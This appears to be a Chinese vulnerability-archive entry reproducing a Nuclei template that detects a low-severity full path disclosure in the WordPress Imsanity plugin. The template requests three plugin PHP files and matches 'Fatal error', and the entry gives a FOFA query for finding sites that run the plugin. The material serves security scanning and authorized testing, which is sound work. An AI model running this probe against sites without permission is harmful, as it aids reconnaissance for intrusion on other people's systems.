---
title: 'wordpress-imsanity-fpd: WordPress Plugin Imsanity - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress Plugin Imsanity
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-imsanity-fpd.yaml
biupoc_url: https://poc.biu.life/ti/O1l8EYjJDl2OcnKdIpJrwZ57ZLEOAOD1S9t2-AQOUVm3PUa8Rb57otLOH4_yHoG-AN6w8Td5qUhKh20yw4R1s18nTGuntXWrjZY-qFtsU-dKHt2Vfltw
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-imsanity-full-path-disclosure_28377
- https://s4e.io/tools/wordpress-plugin-imsanity-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-imsanity-fpd.yaml
- https://wordpress.org/plugins/imsanity/
---

# wordpress-imsanity-fpd: WordPress Plugin Imsanity - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/O1l8EYjJDl2OcnKdIpJrwZ57ZLEOAOD1S9t2-AQOUVm3PUa8Rb57otLOH4_yHoG-AN6w8Td5qUhKh20yw4R1s18nTGuntXWrjZY-qFtsU-dKHt2Vfltw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin Imsanity
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Imsanity plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wordpress-imsanity-fpd

info:
  name: WordPress Plugin Imsanity - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Imsanity plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/imsanity/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: imsanity
    framework: wordpress
    fofa-query: body="/wp-content/plugins/imsanity/"
  tags: wp,wordpress,wp-plugin,fpd,imsanity,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/imsanity/libs/imagecreatefrombmp.php"
      - "{{BaseURL}}/wp-content/plugins/imsanity/ajax.php"
      - "{{BaseURL}}/wp-content/plugins/imsanity/settings.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "plugins/imsanity"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022030e0a02454ddecdb93fd1bf8892f215b9a711c0dbafd68205fc59332fc3a298f0220187f2173d5d1606ae86d5cb140c556b69343af81452c1272691124bc97437495:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-imsanity-fpd-wordpress-plugin-imsanity-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-imsanity-fpd-wordpress-plugin-imsanity-full-path-disclosure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-imsanity-full-path-disclosure_28377
- https://s4e.io/tools/wordpress-plugin-imsanity-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-imsanity-fpd.yaml
- https://wordpress.org/plugins/imsanity/
